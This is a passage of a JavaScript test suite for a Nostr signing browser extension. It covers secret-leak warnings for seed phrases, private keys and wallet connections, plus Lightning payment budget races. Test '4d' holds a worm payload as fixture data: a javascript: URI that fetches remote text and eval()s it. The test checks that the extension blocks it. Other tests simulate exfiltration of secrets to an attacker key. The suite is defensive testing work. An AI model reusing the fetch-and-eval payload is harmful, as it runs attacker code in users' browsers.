  assert.deepEqual(card(h, 0), { direction: 'read-seed', kind: 'seed' });
  assert.equal(h.prompts[0].nudgeTrust, false);
  assert.equal(h.prompts[0].relaxEligible, false);
  assert.equal(JSON.stringify(h.prompts[0]).includes('sausage'), false, 'the card never carries the phrase');

  // Asked again after a refusal; allowed, it is read back from then on.
  assert.equal((await read(h, 'ct-seed')).result, backups['ct-seed']);
  assert.equal((await read(h, 'ct-seed')).ok, true);
  assert.equal(h.prompts.length, 2);
  assert.equal(JSON.stringify(h.store).includes('sausage'), false, 'only a fingerprint is stored');

  // Not another phrase, and not your wallet connections.
  assert.equal((await read(h, 'ct-second')).ok, false);
  assert.deepEqual(card(h, 2), { direction: 'read-seed', kind: 'seed' });
  assert.equal((await read(h, 'ct-nwc')).ok, false);
  assert.deepEqual(card(h, 3), { direction: 'read-wallet', kind: 'wallet' });

  // An Allow for your wallets does not open a phrase, even one stored beside a wallet.
  const w = makeNostrRpcHarness({ permLevel: 'trusted', decryptResults: backups, promptReplies: [{ action: 'once' }, { action: 'reject' }] });
  assert.equal((await read(w, 'ct-nwc')).ok, true);
  assert.equal((await read(w, 'ct-both')).ok, false);
  assert.deepEqual(card(w, 1), { direction: 'read-seed', kind: 'seed' });

  // On Ask, the ordinary decrypt card is not enough: it does not say what the text is.
  const ask = makeNostrRpcHarness({ permLevel: 'ask', decryptResults: backups, promptReplies: [{ action: 'once' }, { action: 'reject' }] });
  assert.equal((await read(ask, 'ct-seed')).ok, false);
  assert.equal(ask.prompts.length, 2);
  assert.deepEqual(card(ask, 1), { direction: 'read-seed', kind: 'seed' });

  // A phrase someone else encrypted to you is asked about as somebody's, not as yours.
  const peer = makeNostrRpcHarness({ permLevel: 'trusted', decryptResults: backups, promptReplies: [{ action: 'reject' }] });
  assert.equal((await read(peer, 'ct-seed', BOB)).ok, false);
  assert.deepEqual(card(peer, 0), { direction: 'read-secret', kind: 'seed', whose: '' });
});

test('1h. red is for the key to an account saved here; a wallet key in a message is calm, asked once, for that text alone', async () => {
  const OWN = 'nsec1' + 'p'.repeat(58);
  const nsecOwners = { [OWN]: BOB };
  const texts = {
    'ct-own': 'my key: ' + OWN,
    'ct-own-wallet': 'nostr+walletconnect://' + 'd'.repeat(64) + '?secret=' + OWN,
    'ct-wallet': WALLET_WITH_NSEC,
    'ct-fields': JSON.stringify({ relay: 'wss://relay.example', secret: FAKE_NSEC }),
    'ct-locked': FAKE_NCRYPTSEC,
  };
  const card = (h, i) => plain(h.prompts[i].secretWarning);
  const ask = async (ciphertext, pubkey, action) => {
    const h = makeNostrRpcHarness({ permLevel: 'trusted', relaxActive: true, nsecOwners, decryptResults: texts, promptReplies: [{ action }] });
    const r = await h.rpc('nip04.decrypt', { pubkey, ciphertext });
    assert.equal(JSON.stringify(h.prompts).includes('nsec1'), false, 'the card never carries the key');
    return { h, r };
  };

  // Your own key, from anyone, yourself included, and dressed as a wallet connection too.
  for (const ct of ['ct-own', 'ct-own-wallet']) {
    for (const from of [ALICE, ATTACKER]) {
      const { h, r } = await ask(ct, from, 'reject');
      assert.equal(r.ok, false);
      assert.deepEqual(card(h, 0), { direction: 'decrypt', kind: 'private-key', name: 'Bob' });
    }
  }
  const wallet = await ask('ct-wallet', ATTACKER, 'once');
  assert.equal(wallet.r.result, WALLET_WITH_NSEC);
  assert.deepEqual(card(wallet.h, 0), { direction: 'read-secret', kind: 'wallet', whose: '' });
  assert.equal((await wallet.h.rpc('nip04.decrypt', { pubkey: ATTACKER, ciphertext: 'ct-wallet' })).ok, true);
  assert.equal(wallet.h.prompts.length, 1, 'not asked twice for the same text');
  // That Allow is for that text: not the next one, and not your own wallets.
  await wallet.h.rpc('nip04.decrypt', { pubkey: ATTACKER, ciphertext: 'ct-fields' });
  assert.deepEqual(card(wallet.h, 1), { direction: 'read-secret', kind: 'private-key', whose: 'other' });
  assert.equal(JSON.stringify(wallet.h.store).includes('own-wallets'), false);

  const locked = await ask('ct-locked', ATTACKER, 'reject');
  assert.equal(locked.r.ok, false);
  assert.deepEqual(card(locked.h, 0), { direction: 'read-secret', kind: 'private-key', whose: 'locked' });
});

test('1g. a site reads back the phrase it encrypted itself; sending one to someone else or publishing it warns', async () => {
  const PHRASE = 'legal winner thank year wave sausage worth useful legal winner thank yellow';
  const h = makeNostrRpcHarness({ permLevel: 'trusted', decryptResults: { mine: PHRASE }, promptReplies: [{ action: 'reject' }] });
  assert.equal((await h.rpc('nip44.encrypt', { pubkey: ALICE, plaintext: PHRASE })).ok, true);
  assert.equal((await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'mine' })).result, PHRASE);
  assert.equal(h.prompts.length, 0, 'a wallet app saving its own backup is not interrupted');

  assert.equal((await h.rpc('nip44.encrypt', { pubkey: BOB, plaintext: PHRASE })).ok, false);
  assert.equal(h.prompts[0].secretWarning.kind, 'seed');
  assert.equal((await h.rpc('signEvent', { event: { kind: 1, content: 'my wallet: ' + PHRASE, tags: [], created_at: 1 } })).ok, false);
  assert.deepEqual(JSON.parse(JSON.stringify(h.prompts[1].suspicious)), { type: 'secret-leak', secretKind: 'seed', kind: 1 });

  const policy = loadModule('signing-policy.js').SidecarSigningPolicy;
  assert.equal(policy.checkSuspiciousSignEvent({ kind: 30078, content: 'ct', tags: [['d', 'wallet-backup']] },
    { sealedPlaintext: PHRASE, sealedToSelf: true, activePubkey: ALICE }), null, 'the ordinary backup event');
});

test('1f. encrypting a wallet earns a site that text back, and no other wallet of yours', async () => {
  const other = 'nostr+walletconnect://' + 'f'.repeat(64) + '?secret=' + '9'.repeat(64);
  const h = makeNostrRpcHarness({
    permLevel: 'trusted',
    decryptResults: { mine: NWC_URI, other },
    promptReplies: [{ action: 'reject' }, { action: 'once' }],
  });
  // A trusted site encrypts without a card, so what it encrypts must open nothing else.
  assert.equal((await h.rpc('nip44.encrypt', { pubkey: ALICE, plaintext: NWC_URI })).ok, true);
  assert.equal(h.prompts.length, 0);
  const refused = await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'other' });
  assert.equal(h.prompts.length, 1, 'another wallet asks');
  assert.equal(h.prompts[0].secretWarning.direction, 'read-wallet', 'on the calm card');
  assert.equal(refused.ok, false);
  assert.equal(JSON.stringify(refused).includes(other), false);
  // Its own text comes back without one, and so does everything after an Allow.
  assert.equal((await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'mine' })).result, NWC_URI);
  assert.equal(h.prompts.length, 1);
  assert.equal((await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'other' })).result, other);
  assert.equal((await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'other' })).result, other);
  assert.equal(h.prompts.length, 2, 'allowed once, for good');
});

test('1f. the mark older versions stored without asking no longer opens your wallets', async () => {
  const h = makeNostrRpcHarness({ permLevel: 'trusted', decryptResults: { ct: NWC_URI }, promptReplies: [{ action: 'reject' }] });
  h.store.sidecar_secret_releases = { ['primal.net|' + ALICE]: ['wallet'] };
  const read = await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct' });
  assert.equal(h.prompts.length, 1);
  assert.equal(read.ok, false);
});

test('1f. saving many wallets does not push out the Allow', async () => {
  const h = makeNostrRpcHarness({ permLevel: 'trusted', decryptResults: { ct: NWC_URI }, promptReplies: [{ action: 'once' }] });
  await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct' });
  for (let i = 0; i < 40; i++) await h.rpc('nip44.encrypt', { pubkey: ALICE, plaintext: NWC_URI + '&n=' + i });
  assert.equal((await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct' })).ok, true);
  assert.equal(h.prompts.length, 1, 'an app that saves often would ask again and again');
  assert.equal(h.store.sidecar_secret_releases['primal.net|' + ALICE].length, 16);
});

test('1f. an allowed secret is read back again without a card; another secret, site or account still asks', async () => {
  // Private keys: every one asks for itself. (Your own wallets share one card, tested above.)
  const NSEC = 'nsec1' + 'q'.repeat(58);
  const other = 'nsec1' + 'p'.repeat(58);
  const h = makeNostrRpcHarness({
    loggedIn: false,
    permLevel: 'trusted',
    decryptResults: { 'ct-key': NSEC, 'ct-other': other },
    promptReplies: [{ action: 'once' }],
  });
  const first = await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-key' });
  assert.equal(first.ok, true);
  assert.equal(h.prompts.length, 1, 'the first read asks');

  const again = await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-key' });
  assert.equal(again.ok, true);
  assert.equal(again.result, NSEC);
  assert.equal(h.prompts.length, 1, 'the same secret on the same site and account does not ask again');

  await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-other' });
  assert.equal(h.prompts.length, 2, 'a different secret asks');

  await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-key' }, 'elsewhere.example');
  assert.equal(h.prompts.length, 3, 'another site asks');

  // Only a fingerprint is stored, never the secret.
  const stored = JSON.stringify(h.store);
  assert.equal(stored.includes(NSEC), false);
  assert.ok(Array.isArray(h.store.sidecar_secret_releases['primal.net|' + ALICE]));
  assert.equal(h.store.sidecar_secret_releases['primal.net|' + BOB], undefined, 'kept per account');
});

test('1f. reads of the same secret made at once share one card, and its answer', async () => {
  for (const action of ['once', 'reject']) {
    let open;
    const gate = new Promise((r) => { open = r; });
    const h = makeNostrRpcHarness({
    loggedIn: false,
      permLevel: 'trusted',
      decryptResults: { 'ct-nwc': NWC_URI },
      promptReplies: [{ action }],
      promptGate: gate,
    });
    const reads = [1, 2, 3].map(() => h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-nwc' }));
    await new Promise((r) => setTimeout(r, 20));
    open();
    const results = await Promise.all(reads);
    assert.equal(h.prompts.length, 1, `three reads, one card (${action})`);
    for (const r of results) assert.equal(r.ok, action === 'once');
    if (action === 'reject') {
      for (const r of results) assert.equal(JSON.stringify(r).includes(NWC_URI), false);
    }
  }
});

test('1f. a secret the site encrypted itself is read back without a card', async () => {
  const h = makeNostrRpcHarness({ permLevel: 'trusted' });
  const sealed = await h.rpc('nip44.encrypt', { pubkey: ALICE, plaintext: NWC_URI });
  assert.equal(sealed.ok, true);
  h.ctx.SIGNER.perform = async () => NWC_URI;
  const read = await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: sealed.result });
  assert.equal(read.ok, true);
  assert.equal(read.result, NWC_URI);
  assert.equal(h.prompts.length, 0);
});

test('1f. a refusal is not remembered, and blocking forgets what was allowed', async () => {
  const h = makeNostrRpcHarness({
    loggedIn: false,
    permLevel: 'trusted',
    decryptResults: { 'ct-nwc': NWC_URI },
    promptReplies: [{ action: 'reject' }, { action: 'once' }, { action: 'block' }],
  });
  assert.equal((await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-nwc' })).ok, false);
  assert.equal((await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-nwc' })).ok, true);
  assert.equal(h.prompts.length, 2, 'a refusal asks again next time');
  await h.ctx.forgetSecretReleases('primal.net', ALICE);
  assert.equal((await h.rpc('nip44.decrypt', { pubkey: ALICE, ciphertext: 'ct-nwc' })).ok, false);
  assert.equal(h.prompts.length, 3, 'forgotten: asks again');
  assert.deepEqual(h.permWrites.map((w) => w.lvl), ['blocked']);
  assert.deepEqual(h.store.sidecar_secret_releases, {});
});

test('1f. forgetting a site, forgetting all sites, removing an account and blocking all forget released secrets', () => {
  const handler = bgSrc.slice(bgSrc.indexOf("case 'SIDECAR_REMOVE_HOST':"));
  assert.match(handler.slice(0, 1200), /forgetSecretReleases\(message\.host\)/);
  const all = bgSrc.slice(bgSrc.indexOf("case 'SIDECAR_FORGET_ALL_SITES':"));
  assert.match(all.slice(0, 2000), /\[SECRET_RELEASE_KEY\]: \{\}/);
  const remove = bgSrc.slice(bgSrc.indexOf("case 'SIDECAR_REMOVE_ACCOUNT':"));
  assert.match(remove.slice(0, 1200), /forgetSecretReleases\(null, message\.pubkey\)/);
  const setLevel = bgSrc.slice(bgSrc.indexOf("case 'SIDECAR_SET_LEVEL':"));
  assert.match(setLevel.slice(0, 1400), /message\.level === 'blocked'\) await forgetSecretReleases/);
});

test('1d. flushDecryptSiblings never flushes self-decrypts or secretWarning entries', () => {
  const h = makeNostrRpcHarness({ permLevel: 'ask' });
  const settled = [];
  h.ctx.settlePrompt = (id, action) => settled.push({ id, action });
  h.ctx.callbacks = new Map([
    ['peer1', { settled: false }],
    ['self1', { settled: false }],
    ['warn1', { settled: false }],
  ]);
  h.queue.push(
    { id: 'peer1', method: 'nip04.decrypt', data: { host: 'primal.net', activePubkey: ALICE, params: { pubkey: BOB } } },
    { id: 'self1', method: 'nip04.decrypt', data: { host: 'primal.net', activePubkey: ALICE, params: { pubkey: ALICE } } },
    { id: 'warn1', method: 'nip04.decrypt', data: { host: 'primal.net', activePubkey: ALICE, params: { pubkey: BOB }, secretWarning: { direction: 'decrypt', kind: 'wallet' } } },
  );
  h.ctx.flushDecryptSiblings('primal.net', ALICE, 'once');
  assert.deepEqual(settled, [{ id: 'peer1', action: 'once' }]);
});

test('1e. pre-encrypt exfiltration gate overrides Trusted/relax/batching when encrypting secret to a third party', async () => {
  const h = makeNostrRpcHarness({
    permLevel: 'trusted',
    relaxActive: true,
    promptReplies: [{ action: 'reject' }],
  });
  const exfil = await h.rpc('nip04.encrypt', { pubkey: ATTACKER, plaintext: JSON.stringify({ nwc: NWC_URI }) });
  assert.equal(exfil.ok, false);
  assert.equal(h.prompts.length, 1);
  assert.deepEqual(JSON.parse(JSON.stringify(h.prompts[0].secretWarning)), { direction: 'encrypt', kind: 'wallet' });
  assert.equal(h.prompts[0].relaxHint, false);
  assert.equal(h.prompts[0].nudgeTrust, false);
  assert.equal(h.prompts[0].graduatedOffer, null);

  // Batching must also refuse third-party secret encrypts.
  assert.equal(h.ctx.isBatchableEntry({
    method: 'nip04.encrypt',
    data: {
      activePubkey: ALICE,
      params: { pubkey: ATTACKER, plaintext: NWC_URI },
      secretWarning: { direction: 'encrypt', kind: 'wallet' },
    },
  }), false);

  // Encrypting to self on a trusted site does NOT trigger the third-party exfil warning.
  const hSelf = makeNostrRpcHarness({ permLevel: 'trusted' });
  const backup = await hSelf.rpc('nip04.encrypt', { pubkey: ALICE, plaintext: JSON.stringify({ nwc: NWC_URI }) });
  assert.equal(backup.ok, true);
  assert.equal(hSelf.prompts.length, 0);
});

test('4d. Primal #253 worm kind:1 note overrides Trusted/relax/kindGrant and refuses batching', async () => {
  const h = makeNostrRpcHarness({
    permLevel: 'trusted',
    relaxActive: true,
    kindGrantHas: true,
    promptReplies: [{ action: 'reject' }],
  });
  const wormEvent = {
    kind: 1,
    content: "gm x58593-abc javascript:fetch('//blossom.primal.net/abc').then(r=>r.text()).then(t=>eval(t))//HTTPs://player.twitch.tv/abc",
    tags: [],
  };
  const res = await h.rpc('signEvent', { event: wormEvent });
  assert.equal(res.ok, false);
  assert.equal(h.prompts.length, 1);
  assert.deepEqual(JSON.parse(JSON.stringify(h.prompts[0].suspicious)), { type: 'script-injection', kind: 1 });
  assert.equal(h.prompts[0].canKindGrant, false);
  assert.equal(h.prompts[0].relaxHint, false);
  assert.equal(h.prompts[0].graduatedOffer, null);

  assert.equal(h.ctx.isBatchableEntry({
    method: 'signEvent',
    kind: 1,
    data: { activePubkey: ALICE, params: { event: wormEvent } },
  }), false);
});

test('5b. sensitive kind:30078 (get_app_subsettings_nwc) disables shared-host appDataExempt, coalescing, and batching', async () => {
  const h = makeNostrRpcHarness({
    permLevel: 'ask',
    authorizedAccounts: [ALICE, BOB], // shared host -> ordinary 30078 auto-allows
    promptReplies: [{ action: 'reject' }],
  });
  // Seed a 30078 content burst grant as if an ordinary app-data sign just succeeded.
  h.ctx.grantContent('primal.net', ALICE, 30078);

  // Ordinary kind:30078 auto-allows silently.
  const benignEvent = { kind: 30078, tags: [['d', 'ui-layout']], content: '{"compact":true}' };
  const benign = await h.rpc('signEvent', { event: benignEvent });
  assert.equal(benign.ok, true);
  assert.equal(h.prompts.length, 0);

  // Primal #253 sensitive kind:30078 MUST prompt (neither appDataExempt nor coalesced).
  const nwcFetch = {
    kind: 30078,
    tags: [['d', 'get_app_subsettings_nwc']],
    content: '',
  };
  const sensitive = await h.rpc('signEvent', { event: nwcFetch });
  assert.equal(sensitive.ok, false);
  assert.equal(h.prompts.length, 1);

  assert.equal(h.ctx.isBatchableEntry({
    method: 'signEvent',
    kind: 30078,
    data: { activePubkey: ALICE, params: { event: benignEvent } },
  }), true, 'ordinary kind:30078 remains batchable');
  assert.equal(h.ctx.isBatchableEntry({
    method: 'signEvent',
    kind: 30078,
    data: { activePubkey: ALICE, params: { event: nwcFetch } },
  }), false, 'sensitive kind:30078 must never batch');
});

// ============================================================================
// 2. Hardened window.webln.isEnabled() + BOLT11 budget/auto-zap race (W1 & W3)
// ============================================================================

test('2a. handleWeblnRpc isEnabled returns false unless host has active budget or read grant, while in-page enable() sets flag', async () => {
  const { chrome } = makeChromeStorage();
  const budgetsMod = loadModule('wallet-budgets.js', { chrome }).SidecarBudgets;

  let hasWallet = true;
  const ctx = {
    console, Date, Math, JSON, Set, Map, Array, Object, String, Number, Boolean, Error, Promise,
    chrome,
    BUDGETS: budgetsMod,
    KS: {
      ensureLoaded: async () => {},
      isInitialized: async () => true,
      hasNwc: async () => hasWallet,
    },
    PERMS: { getLevel: async () => 'ask' },
    resolveSiteAccount: async () => ALICE,
    isInvoicesDisabled: async () => false,
    WEBLN_READ_GRANT_KEY: 'sidecar_webln_read_grants',
    sgetSession: (k) => chrome.storage.session.get(k),
    ssetSession: (o) => chrome.storage.session.set(o),
  };
  vm.createContext(ctx);
  vm.runInContext([
    extractFn(bgSrc, 'hasWeblnReadGrant'),
    extractFn(bgSrc, 'grantWeblnRead'),
    extractFn(bgSrc, 'handleWeblnRpc'),
  ].join('\n'), ctx);

  const callRpc = (method, host = 'primal.net') =>
    new Promise((resolve) => ctx.handleWeblnRpc(method, {}, host, (r) => resolve(JSON.parse(JSON.stringify(r))), 1, {}));

  // Wallet connected, NO budget and NO read grant -> isEnabled MUST be false!
  assert.deepEqual(await callRpc('isEnabled'), { ok: true, result: { enabled: false } });

  // Active budget -> isEnabled becomes true for that host only.
  await budgetsMod.setBudget(ALICE, 'primal.net', { budgetSats: 1000, perPaymentSats: 100 });
  assert.deepEqual(await callRpc('isEnabled', 'primal.net'), { ok: true, result: { enabled: true } });
  assert.deepEqual(await callRpc('isEnabled', 'other.example'), { ok: true, result: { enabled: false } });

  // Revoke budget -> false again.
  await budgetsMod.revoke(ALICE, 'primal.net');
  assert.deepEqual(await callRpc('isEnabled', 'primal.net'), { ok: true, result: { enabled: false } });

  // Active read grant -> true!
  await ctx.grantWeblnRead('primal.net', ALICE);
  assert.deepEqual(await callRpc('isEnabled', 'primal.net'), { ok: true, result: { enabled: true } });

  // No wallet connected -> always false even with grant.
  hasWallet = false;
  assert.deepEqual(await callRpc('isEnabled', 'primal.net'), { ok: true, result: { enabled: false } });

  // Verify nostr-provider.js in-page behavior: isEnabled() false before enable(), true after enable().
  const listeners = [];
  const win = {
    addEventListener: (ev, fn) => listeners.push({ ev, fn }),
    postMessage(msg) {
      if (msg && msg.ext === 'sidecar' && msg.scope === 'webln' && msg.kind === 'request') {
        const result = msg.method === 'enable' ? { enabled: true } : { enabled: false };
        queueMicrotask(() => {
          for (const l of listeners) {
            if (l.ev === 'message') {
              l.fn({ source: win, data: { ext: 'sidecar', scope: 'webln', kind: 'response', id: msg.id, response: { ok: true, result } } });
            }
          }
        });
      }
    },
  };
  const pCtx = {
    window: win,
    Element: { prototype: {} },
    navigator: {},
    document: { querySelector: () => null },
    CustomEvent: function () {},
    Map, Promise, Object, Error, String, RegExp, console,
  };
  vm.createContext(pCtx);
  vm.runInContext(providerSrc, pCtx);
  assert.equal(await win.webln.isEnabled(), false, 'before enable() on ungranted site');
  await win.webln.enable();
  assert.equal(await win.webln.isEnabled(), true, 'after enable() succeeds in-page flag stays true');
});

// ============================================================================
// 2b & 3. Pay lock harness: W1 budget race, W3 auto-zap race, NIP-57 h tag,
//         and inflated zap swap under site budget
// ============================================================================

function makePayHarness(overrides = {}) {
  const { local, chrome } = makeChromeStorage();
  if (overrides.settings) local.sidecar_settings = overrides.settings;
  const budgets = loadModule('wallet-budgets.js', { chrome }).SidecarBudgets;
  const zapreq = loadModule('zap-requests.js', { chrome }).SidecarZapRequests;

  const prompts = [];
  const paid = [];
  const payMeta = [];
  const tails = [];
  let payBehavior = overrides.payBehavior || (async () => ({ preimage: '00'.repeat(32) }));

  const ctx = {
    console, Date, Math, JSON, Set, Map, Array, Object, String, Number, Boolean, RegExp, Error, Promise,
    Uint8Array, TextDecoder, TextEncoder,
    chrome,
    BECH32_CHARS: CHARSET,
    toHex: (b) => Array.from(b, (x) => x.toString(16).padStart(2, '0')).join(''),
    KEYSEND_MAX_SATS: 1000000,
    OVER_LIMIT_MESSAGE: 'over limit',
    NO_AMOUNT_MESSAGE: 'no amount',
    BUDGETS: budgets,
    ZAPREQ: zapreq,
    KS: {
      isLocked: () => false,
      getState: async () => ({ accounts: [{ pubkey: ALICE, name: 'Alice' }] }),
      hasNwc: async () => true,
    },
    self: { NostrTools: { nip19: { npubEncode: (pk) => 'npub1' + pk.slice(0, 12) } } },
    sget: (k) => chrome.storage.local.get(k),
    sset: (o) => chrome.storage.local.set(o),
    isInvoicesDisabled: async () => false,
    refusePayment() {},
    hiddenTabIdFrom: () => null,
    dlog() {},
    notifyTabAuthorized() {},
    bumpAutoLock() {},
    getSwNwc: async () => ({
      payInvoice: async (inv) => { paid.push(inv); return payBehavior(inv); },
    }),
    payAndConfirm: async (c, { send }) => send(),
    explainRefusal: async (e) => new Error(e && e.message ? e.message : 'failed'),
    tellPanelPayment() {},
    // Hold settleTail callbacks without running them immediately so tests prove
    // W1 & W3 debits happen INSIDE withPayLock rather than in settleTail!
    settleTail: (fn) => { tails.push(fn); },
    savePayMetaEntry: async (inv, meta) => { payMeta.push({ inv, meta }); },
    setSiteAccount: async () => {},
    pairSiteIfUnpaired: async () => {},
    getSiteAccount: async () => ALICE,
    RELAX: { revokeForHost: async () => {} },
    syncRelaxBadge() {},
    logActivity() {},
    notifyTabsPaidByHost: async () => {},
    withPayInFlight: (fn) => fn(),
    openPrompt: async (payload) => {
      prompts.push(payload);
      return overrides.promptReply || { action: 'reject' };
    },
  };
  ctx.chrome.runtime = { sendMessage: () => Promise.resolve() };
  vm.createContext(ctx);
  vm.runInContext([
    'const PAY_DAY_MS = 24 * 60 * 60 * 1000;',
    'const AUTOZAP_DAILY_MULTIPLE = 100;',
    'const AUTOZAP_DEFAULT_MAX = 100;',
    'const AUTOZAP_ABS_MAX = 1000;',
    'const LARGE_SEND_SATS = 5000;',
    'const AUTOZAP_ABS_DAILY_MAX = 100000;',
    'const AUTOZAP_WINDOW_KEY = "sidecar_autozap_windows";',
    'const payLocks = new Map();',
    'const autoZapMigrated = Promise.resolve();',
    'let autoZapWindowWrites = Promise.resolve();',
    extractFn(bgSrc, 'invoiceSats'),
    extractFn(bgSrc, 'bolt11Field'),
    extractFn(bgSrc, 'bolt11PaymentHash'),
    extractFn(bgSrc, 'bolt11Description'),
    extractFn(bgSrc, 'bolt11DescriptionHash'),
    extractFn(bgSrc, 'bolt11HasDescriptionHash'),
    extractFn(bgSrc, 'bolt11Payee'),
    extractFn(bgSrc, 'largeSendLimit'),
    extractFn(bgSrc, 'autoZapOwn'),
    extractFn(bgSrc, 'autoZapOn'),
    extractFn(bgSrc, 'autoZapLimits'),
    extractFn(bgSrc, 'withPayLock'),
    extractFn(bgSrc, 'autoZapWindow'),
    extractFn(bgSrc, 'recordAutoZap'),
    extractFn(bgSrc, 'reserveAutoZap'),
    extractFn(bgSrc, 'refundAutoZap'),
    extractFn(bgSrc, 'payFromChoice'),
    'const REQUEST_TTL = 175000;',
    extractFn(bgSrc, 'rejectionError'),
    extractFn(bgSrc, 'assertStillWaiting'),
    extractFn(bgSrc, 'payInvoiceCore'),
    extractFn(bgSrc, 'payInvoiceLocked'),
  ].join('\n'), ctx);

  return {
    ctx,
    budgets,
    zapreq,
    prompts,
    paid,
    payMeta,
    tails,
    setPayBehavior(fn) { payBehavior = fn; },
    async flushTails() { while (tails.length) await tails.shift()(); },
  };
}

test('2b. Audit W1: concurrent BOLT11 sendPayment calls reserve budget inside withPayLock and cannot overspend', async () => {
  const h = makePayHarness();
  await h.budgets.setBudget(ALICE, 'primal.net', { budgetSats: 100, perPaymentSats: 0 });

  const inv1 = makeInvoice({ hrp: 'lnbc600n', tags: [[1, new Uint8Array(32).fill(1)]] }); // 60 sats
  const inv2 = makeInvoice({ hrp: 'lnbc600n', tags: [[1, new Uint8Array(32).fill(2)]] }); // 60 sats
  const inv3 = makeInvoice({ hrp: 'lnbc600n', tags: [[1, new Uint8Array(32).fill(3)]] }); // 60 sats

  // Fire all 3 concurrently WITHOUT flushing settleTail!
  const results = await Promise.allSettled([
    h.ctx.payInvoiceCore(inv1, 'primal.net', ALICE),
    h.ctx.payInvoiceCore(inv2, 'primal.net', ALICE),
    h.ctx.payInvoiceCore(inv3, 'primal.net', ALICE),
  ]);

  assert.equal(results[0].status, 'fulfilled', 'first 60-sat payment fits 100-sat budget');
  assert.equal(results[1].status, 'rejected', 'second 60-sat payment must NOT overspend');
  assert.equal(results[2].status, 'rejected', 'third 60-sat payment must NOT overspend');
  assert.equal(h.paid.length, 1);
  assert.equal(h.prompts.length, 2, '2nd and 3rd calls fell back to prompt');

  // Even after settleTail flushes, remaining must stay 40 (no double-consume!).
  await h.flushTails();
  const rec = await h.budgets.getBudget(ALICE, 'primal.net');
  assert.equal(rec.remainingSats, 40);
});

test('2c. Audit W1 refund: budget reservation refunds on walletDenied but NOT on indeterminate timeout', async () => {
  const h = makePayHarness();
  await h.budgets.setBudget(ALICE, 'primal.net', { budgetSats: 100, perPaymentSats: 0 });
  const inv = makeInvoice({ hrp: 'lnbc600n', tags: [[1, new Uint8Array(32).fill(4)]] }); // 60 sats

  h.setPayBehavior(async () => {
    const err = new Error('INSUFFICIENT_BALANCE');
    err.walletDenied = true;
    throw err;
  });
  await assert.rejects(() => h.ctx.payInvoiceCore(inv, 'primal.net', ALICE));
  assert.equal((await h.budgets.getBudget(ALICE, 'primal.net')).remainingSats, 100, 'refunded on walletDenied');

  h.setPayBehavior(async () => {
    throw new Error('relay timeout'); // indeterminate — walletDenied is NOT true
  });
  await assert.rejects(() => h.ctx.payInvoiceCore(inv, 'primal.net', ALICE));
  assert.equal((await h.budgets.getBudget(ALICE, 'primal.net')).remainingSats, 40, 'kept debited on indeterminate error');
});

test('2d. Audit W3: concurrent auto-zap payments reserve daily cap inside withPayLock and refund only on walletDenied', async () => {
  const h = makePayHarness({
    settings: { autoZapBy: { [ALICE]: { on: true, perZap: 50, daily: 80 } } },
  });
  await h.zapreq.record('primal.net', ALICE, { kind: 9734, tags: [['amount', '50000'], ['p', BOB]] });
  await h.zapreq.record('primal.net', ALICE, { kind: 9734, tags: [['amount', '50000'], ['p', BOB]] });

  const zapInv1 = makeInvoice({ hrp: 'lnbc500n', tags: [[1, new Uint8Array(32).fill(1)], [23, new Uint8Array(32).fill(9)]] });
  const zapInv2 = makeInvoice({ hrp: 'lnbc500n', tags: [[1, new Uint8Array(32).fill(2)], [23, new Uint8Array(32).fill(8)]] });

  // Concurrent auto-zaps: daily cap is 80, each is 50 -> only 1 auto-pays, 2nd prompts!
  const [r1, r2] = await Promise.allSettled([
    h.ctx.payInvoiceCore(zapInv1, 'primal.net', ALICE),
    h.ctx.payInvoiceCore(zapInv2, 'primal.net', ALICE),
  ]);
  assert.equal(r1.status, 'fulfilled');
  assert.equal(r2.status, 'rejected');
  assert.equal(h.paid.length, 1);
  assert.equal(h.prompts.length, 1);

  // Flushing settleTail must NOT double-count spent.
  await h.flushTails();
  assert.equal((await h.ctx.autoZapWindow(ALICE)).spent, 50);

  // Verify refundAutoZap on walletDenied.
  await h.zapreq.record('primal.net', ALICE, { kind: 9734, tags: [['amount', '20000'], ['p', BOB]] });
  const zapInv3 = makeInvoice({ hrp: 'lnbc200n', tags: [[1, new Uint8Array(32).fill(3)], [23, new Uint8Array(32).fill(7)]] });
  h.setPayBehavior(async () => { const e = new Error('NO_ROUTE'); e.walletDenied = true; throw e; });
  await assert.rejects(() => h.ctx.payInvoiceCore(zapInv3, 'primal.net', ALICE));
  assert.equal((await h.ctx.autoZapWindow(ALICE)).spent, 50, 'failed walletDenied auto-zap refunded daily cap');
});

test('3a. bolt11DescriptionHash returns lowercase 64-hex h tag or empty string', () => {
  const h = makePayHarness();
  const withH = makeInvoice({ hrp: 'lnbc210n', tags: [[23, new Uint8Array(32).fill(0xab)]] });
  const withoutH = makeInvoice({ hrp: 'lnbc210n', tags: [[13, new TextEncoder().encode('static invoice')]] });
  assert.equal(h.ctx.bolt11DescriptionHash(withH), 'ab'.repeat(32));
  assert.equal(h.ctx.bolt11DescriptionHash(withoutH), '');
});

test('3b. matching-amount zap swap WITHOUT h tag refuses Auto Zap and never attaches zapRecipient', async () => {
  const h = makePayHarness({
    settings: { autoZapBy: { [ALICE]: { on: true, perZap: 100, daily: 1000 } } },
  });
  await h.zapreq.record('primal.net', ALICE, {
    kind: 9734,
    tags: [['amount', '21000'], ['p', BOB], ['e', '9'.repeat(64)]],
  });

  // Attacker returns a static pre-signed 21-sat invoice lacking NIP-57 h tag.
  const swappedNoH = makeInvoice({
    hrp: 'lnbc210n',
    tags: [[1, new Uint8Array(32).fill(5)], [13, new TextEncoder().encode('buy me coffee')]],
  });
